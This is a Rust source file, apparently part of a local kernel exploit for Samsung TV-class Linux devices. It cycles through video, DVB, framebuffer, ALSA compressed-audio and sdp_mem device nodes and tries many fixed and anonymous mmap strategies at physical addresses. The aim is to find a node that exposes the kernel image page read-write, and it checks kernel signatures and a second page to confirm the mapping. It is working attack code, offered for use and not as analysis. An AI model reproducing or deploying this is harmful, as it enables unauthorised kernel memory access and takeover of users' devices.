//! Device node discovery that exposes the kernel image page.

use crate::memory::{MemRange, inside_ram, walk_second_page};
use crate::physmem::{
    MapStrategy, O_CLOEXEC, O_NONBLOCK, O_RDWR, PROT_RW, map_page, open_node, read_header,
};
use crate::variant::{Variant, sig_variant};
use std::fs;
use std::os::fd::{AsRawFd, OwnedFd};
use std::time::Duration;

const EXTRA_NODES: [&str; 11] = [
    "/dev/dvb/adapter0/dvr0",
    "/dev/dvb/adapter0/demux0",
    "/dev/fb0",
    "/dev/fb1",
    "/dev/dri/card0",
    "/dev/ion",
    "/dev/dma_heap/system",
    "/dev/media0",
    "/dev/v4l-subdev0",
    "/dev/sdp_mem",
    "/dev/sdp_hwmem",
];

const SDP_MEM_PATH: &str = "/dev/sdp_mem";
const FIXED_MAP_ADDRESS: usize = 0x6C30_0000;

pub(crate) struct FoundNode {
    pub path: String,
    pub fd: OwnedFd,
    pub base_phys: u32,
    pub variant: Variant,
    pub mode: MapStrategy,
    pub note: String,
}

pub(crate) struct Discovered {
    pub found: Option<FoundNode>,
    pub node_diag: String,
    pub alsa_note: String,
    pub sdp_note: String,
    pub alsa_tries: u32,
    pub is_alsa: bool,
    pub sdp_hit: bool,
    pub map_choice: MapStrategy,
}

struct SingleInfo {
    path: String,
    base: u32,
    variant: Variant,
    mode: MapStrategy,
}

pub(crate) fn discover_nodes(
    ranges: &[MemRange],
    have_mem: bool,
    candidates: &[u32],
) -> Discovered {
    let mut node_diag = String::new();
    if let Some((path, fd, base_phys, variant, private_map)) =
        find_video(ranges, have_mem, candidates, &mut node_diag)
    {
        let mode = MapStrategy {
            name: if private_map {
                "anon-priv"
            } else {
                "anon-shared"
            },
            path: None,
            fixed: 0,
            prot: PROT_RW,
            flags: if private_map {
                libc::MAP_PRIVATE
            } else {
                libc::MAP_SHARED
            },
            reopen: false,
        };
        return Discovered {
            found: Some(FoundNode {
                path,
                fd,
                base_phys,
                variant,
                mode: mode.clone(),
                note: String::new(),
            }),
            node_diag,
            alsa_note: String::new(),
            sdp_note: String::new(),
            alsa_tries: 0,
            is_alsa: false,
            sdp_hit: false,
            map_choice: mode,
        };
    }

    let mut alsa_tries = 0u32;
    let mut alsa_note = String::new();
    let mut found: Option<FoundNode> = None;
    for attempt in 0..12 {
        match find_alsa(ranges, have_mem, candidates) {
            Ok(node) => {
                alsa_note = node.note.clone();
                found = Some(node);
            }
            Err(note) => alsa_note = note,
        }
        alsa_tries += 1;
        if found.is_some() {
            break;
        }
        if attempt < 11 {
            std::thread::sleep(Duration::from_secs(1));
        }
    }
    if let Some(node) = found {
        let map_choice = node.mode.clone();
        return Discovered {
            found: Some(node),
            node_diag,
            alsa_note,
            sdp_note: String::new(),
            alsa_tries,
            is_alsa: true,
            sdp_hit: false,
            map_choice,
        };
    }

    match find_sdp_mem(ranges, have_mem, candidates) {
        Ok(node) => {
            let sdp_note = node.note.clone();
            let map_choice = node.mode.clone();
            Discovered {
                found: Some(node),
                node_diag,
                alsa_note,
                sdp_note,
                alsa_tries,
                is_alsa: true,
                sdp_hit: true,
                map_choice,
            }
        }
        Err(sdp_note) => Discovered {
            found: None,
            node_diag,
            alsa_note,
            sdp_note,
            alsa_tries,
            is_alsa: false,
            sdp_hit: false,
            map_choice: MapStrategy {
                name: "anon-shared",
                path: None,
                fixed: 0,
                prot: PROT_RW,
                flags: libc::MAP_SHARED,
                reopen: false,
            },
        },
    }
}

fn find_video(
    ranges: &[MemRange],
    have_mem: bool,
    candidates: &[u32],
    node_diag: &mut String,
) -> Option<(String, OwnedFd, u32, Variant, bool)> {
    let nodes = video_nodes();
    node_diag.push_str(&format!("NODES={}", nodes.len()));
    for node in &nodes {
        for open_mode in [O_RDWR | O_NONBLOCK | O_CLOEXEC, O_NONBLOCK | O_CLOEXEC] {
            let read_only = (open_mode & O_RDWR) == 0;
            let fd = match open_node(node, open_mode) {
                Ok(fd) => fd,
                Err(error) => {
                    let name = base_name(node);
                    let video = video_name(&name);
                    node_diag.push_str(&format!(
                        " {name}[{video}]:{}o{error}",
                        if read_only { "ro" } else { "rw" }
                    ));
                    continue;
                }
            };
            let raw = fd.as_raw_fd();
            let mut hit = None;
            for &candidate in candidates {
                if have_mem
                    && !ranges.iter().any(|range| {
                        candidate >= range.start && candidate.wrapping_add(0x1000) <= range.end
                    })
                {
                    continue;
                }
                let page = candidate & 0xffff_f000;
                let flags = if read_only {
                    libc::MAP_PRIVATE
                } else {
                    libc::MAP_SHARED
                };
                let strategy = MapStrategy {
                    name: "video",
                    path: None,
                    fixed: 0,
                    prot: PROT_RW,
                    flags,
                    reopen: false,
                };
                let Ok(header) = read_header(raw, &strategy, page) else {
                    continue;
                };
                if let Some(variant) = sig_variant(&header) {
                    hit = Some((candidate, variant));
                    break;
                }
            }
            if let Some((candidate, variant)) = hit {
                let name = base_name(node);
                let video = video_name(&name);
                node_diag.push_str(&format!(
                    " {name}[{video}]:{}",
                    if read_only { "priv=hit" } else { "rw=hit" }
                ));
                return Some((node.clone(), fd, candidate, variant, read_only));
            }
        }
    }
    None
}

fn find_alsa(ranges: &[MemRange], have_mem: bool, candidates: &[u32]) -> Result<FoundNode, String> {
    let paths = list_alsa_nodes();
    let mut single: Option<SingleInfo> = None;
    let mut single_fd: Option<OwnedFd> = None;
    let mut diag: Vec<String> = Vec::new();
    for path in paths {
        let Ok(fd) = open_node(&path, O_NONBLOCK | O_CLOEXEC) else {
            continue;
        };
        let raw = fd.as_raw_fd();
        let mut mapped_any = false;
        let mut keep_fd = false;
        for strategy in alsa_strategies(&path) {
            for &candidate in candidates {
                if !inside_ram(ranges, have_mem, candidate, 0x1000) {
                    continue;
                }
                let mut header = [0u8; 16];
                if map_page(raw, &strategy, candidate, Some(&mut header)).is_err() {
                    continue;
                }
                mapped_any = true;
                let Some(variant) = sig_variant(&header) else {
                    if diag.len() < 24 && candidate == 0x4000_8000 && strategy.name == "fix-priv" {
                        diag.push(format!(
                            "{}:sig={:08x},{:08x}",
                            base_name(&path),
                            u32::from_le_bytes([header[0], header[1], header[2], header[3]]),
                            u32::from_le_bytes([header[4], header[5], header[6], header[7]])
                        ));
                    }
                    continue;
                };
                let mut second = walk_second_page(candidate);
                if !inside_ram(ranges, have_mem, second, 0x1000) {
                    second = candidate.wrapping_add(0x1000);
                }
                let mut second_result = map_page(raw, &strategy, second, None);
                if second_result.is_err() && second != candidate.wrapping_add(0x1000) {
                    second_result = map_page(raw, &strategy, candidate.wrapping_add(0x1000), None);
                }
                if second_result.is_ok() {
                    let note = format!(
                        "{}:{} base=0x{:08x} 2nd=ok",
                        base_name(&path),
                        strategy.name,
                        candidate
                    );
                    drop(single_fd);
                    return Ok(FoundNode {
                        path,
                        fd,
                        base_phys: candidate,
                        variant,
                        mode: strategy,
                        note,
                    });
                }
                let error = second_result.err().unwrap_or(0);
                if diag.len() < 24 {
                    diag.push(format!(
                        "{}:{}:2nd=E{}",
                        base_name(&path),
                        strategy.name,
                        error
                    ));
                }
                if single.is_none() {
                    single = Some(SingleInfo {
                        path: path.clone(),
                        base: candidate,
                        variant,
                        mode: strategy.clone(),
                    });
                    keep_fd = true;
                }
                break;
            }
        }
        if !mapped_any && diag.len() < 24 {
            diag.push(format!("{}:no-map", base_name(&path)));
        }
        if keep_fd {
            single_fd = Some(fd);
        }
    }
    if let (Some(info), Some(fd)) = (single, single_fd) {
        let note = format!("{} -> one page only ({})", diag.join(";"), info.mode.name);
        return Ok(FoundNode {
            path: info.path,
            fd,
            base_phys: info.base,
            variant: info.variant,
            mode: info.mode,
            note,
        });
    }
    Err(diag.join(";"))
}

fn find_sdp_mem(
    ranges: &[MemRange],
    have_mem: bool,
    candidates: &[u32],
) -> Result<FoundNode, String> {
    let Ok(fd) = open_node(SDP_MEM_PATH, O_RDWR | O_NONBLOCK | O_CLOEXEC) else {
        return Err(String::new());
    };
    let raw = fd.as_raw_fd();
    let mode = MapStrategy {
        name: "sdp-fix-shared",
        path: None,
        fixed: FIXED_MAP_ADDRESS,
        prot: PROT_RW,
        flags: libc::MAP_FIXED | libc::MAP_SHARED,
        reopen: false,
    };
    let mut single: Option<(Variant, u32)> = None;
    let mut diag = String::new();
    for &candidate in candidates {
        if !inside_ram(ranges, have_mem, candidate, 0x1000) {
            continue;
        }
        let page = candidate & 0xffff_f000;
        let Ok(header) = read_header(raw, &mode, page) else {
            continue;
        };
        let Some(variant) = sig_variant(&header) else {
            continue;
        };
        let mut second = walk_second_page(page);
        if !inside_ram(ranges, have_mem, second, 0x1000) {
            second = page.wrapping_add(0x1000);
        }
        let mut second_result = map_page(raw, &mode, second, None);
        if second_result.is_err() && second != page.wrapping_add(0x1000) {
            second_result = map_page(raw, &mode, page.wrapping_add(0x1000), None);
        }
        if second_result.is_ok() {
            let note = format!("sdp_mem:{} base=0x{page:08x} 2nd=ok", mode.name);
            return Ok(FoundNode {
                path: SDP_MEM_PATH.to_string(),
                fd,
                base_phys: page,
                variant,
                mode,
                note,
            });
        }
        let error = second_result.err().unwrap_or(0);
        if single.is_none() {
            single = Some((variant, page));
        }
        diag = format!("sdp_mem:{}:2nd=E{error}", mode.name);
    }
    if let Some((variant, page)) = single {
        return Ok(FoundNode {
            path: SDP_MEM_PATH.to_string(),
            fd,
            base_phys: page,
            variant,
            mode: mode.clone(),
            note: format!("{diag} -> one page only ({})", mode.name),
        });
    }
    Err(diag)
}

fn video_nodes() -> Vec<String> {
    let mut nodes = Vec::new();
    if let Ok(entries) = fs::read_dir("/dev") {
        for entry in entries.flatten() {
            let name = entry.file_name();
            let Some(name) = name.to_str() else {
                continue;
            };
            if name.starts_with("video") {
                nodes.push(format!("/dev/{name}"));
            }
        }
    }
    nodes.sort();
    for path in EXTRA_NODES {
        if fs::metadata(path).is_ok() {
            nodes.push(path.to_string());
        }
    }
    nodes
}

fn video_name(name: &str) -> String {
    let path = format!("/sys/class/video4linux/{name}/name");
    match fs::read_to_string(&path) {
        Ok(text) => text
            .trim()
            .replace(' ', "_")
            .replace(',', ";")
            .chars()
            .take(40)
            .collect(),
        Err(_) => "?".to_string(),
    }
}

fn base_name(path: &str) -> String {
    path.rsplit('/').next().unwrap_or(path).to_string()
}

fn list_alsa_nodes() -> Vec<String> {
    let mut nodes = Vec::new();
    if let Ok(entries) = fs::read_dir("/dev/snd") {
        for entry in entries.flatten() {
            let name = entry.file_name();
            let Some(name) = name.to_str() else {
                continue;
            };
            if name.starts_with("compr") {
                nodes.push(format!("/dev/snd/{name}"));
            }
        }
    }
    if nodes.is_empty() {
        for index in 0..16 {
            nodes.push(format!("/dev/snd/comprC0D{index}"));
        }
    }
    nodes.sort();
    nodes
}

fn alsa_map_addrs() -> Vec<usize> {
    let mut list = vec![FIXED_MAP_ADDRESS];
    for root in ["/proc/device-tree", "/sys/firmware/devicetree/base"] {
        let path = format!("{root}/sdp_mmap/samsung,ae0");
        let Ok(bytes) = fs::read(&path) else {
            continue;
        };
        if bytes.len() >= 12 {
            let mut address = 0u64;
            for byte in &bytes[..8] {
                address = (address << 8) | u64::from(*byte);
            }
            let base = address.wrapping_add(0x230_0000) as usize;
            if !list.contains(&base) {
                list.push(base);
            }
            let next = base.wrapping_add(0x100_000);
            if !list.contains(&next) {
                list.push(next);
            }
        }
        break;
    }
    list
}

fn alsa_strategies(path: &str) -> Vec<MapStrategy> {
    let mut list = Vec::new();
    for map_address in alsa_map_addrs() {
        list.push(MapStrategy {
            name: "fix-priv",
            path: None,
            fixed: map_address,
            prot: PROT_RW,
            flags: libc::MAP_FIXED | libc::MAP_PRIVATE,
            reopen: false,
        });
        list.push(MapStrategy {
            name: "fix-shared",
            path: None,
            fixed: map_address,
            prot: PROT_RW,
            flags: libc::MAP_FIXED | libc::MAP_SHARED,
            reopen: false,
        });
    }
    list.push(MapStrategy {
        name: "anon-shared",
        path: None,
        fixed: 0,
        prot: PROT_RW,
        flags: libc::MAP_SHARED,
        reopen: false,
    });
    list.push(MapStrategy {
        name: "anon-priv",
        path: None,
        fixed: 0,
        prot: PROT_RW,
        flags: libc::MAP_PRIVATE,
        reopen: false,
    });
    list.push(MapStrategy {
        name: "reopen-fix-priv",
        path: Some(path.to_string()),
        fixed: FIXED_MAP_ADDRESS,
        prot: PROT_RW,
        flags: libc::MAP_FIXED | libc::MAP_PRIVATE,
        reopen: true,
    });
    list.push(MapStrategy {
        name: "reopen-anon-shared",
        path: Some(path.to_string()),
        fixed: 0,
        prot: PROT_RW,
        flags: libc::MAP_SHARED,
        reopen: true,
    });
    list.push(MapStrategy {
        name: "ro-fix-shared",
        path: None,
        fixed: FIXED_MAP_ADDRESS,
        prot: 1,
        flags: libc::MAP_FIXED | libc::MAP_SHARED,
        reopen: false,
    });
    list.push(MapStrategy {
        name: "ro-anon-shared",
        path: None,
        fixed: 0,
        prot: 1,
        flags: libc::MAP_SHARED,
        reopen: false,
    });
    list
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn alsa_strategy_order_starts_with_fixed_and_ends_read_only() {
        let strategies = alsa_strategies("/dev/snd/comprC0D0");
        let names: Vec<&str> = strategies.iter().map(|strategy| strategy.name).collect();
        assert_eq!(names.first(), Some(&"fix-priv"));
        assert_eq!(names[1], "fix-shared");
        assert!(names.contains(&"anon-shared"));
        assert!(names.contains(&"anon-priv"));
        assert!(names.contains(&"reopen-fix-priv"));
        assert!(names.contains(&"reopen-anon-shared"));
        assert_eq!(names[names.len() - 2], "ro-fix-shared");
        assert_eq!(names[names.len() - 1], "ro-anon-shared");
        let reopen = strategies
            .iter()
            .find(|strategy| strategy.name == "reopen-fix-priv")
            .unwrap();
        assert!(reopen.reopen);
        assert_eq!(reopen.path.as_deref(), Some("/dev/snd/comprC0D0"));
        let fixed = strategies
            .iter()
            .find(|strategy| strategy.name == "fix-priv")
            .unwrap();
        assert_eq!(fixed.fixed, FIXED_MAP_ADDRESS);
        assert_eq!(fixed.flags, libc::MAP_FIXED | libc::MAP_PRIVATE);
    }

    #[test]
    fn base_name_returns_the_last_segment() {
        assert_eq!(base_name("/dev/video10"), "video10");
        assert_eq!(base_name("/dev/sdp_mem"), "sdp_mem");
        assert_eq!(base_name("video0"), "video0");
    }
}
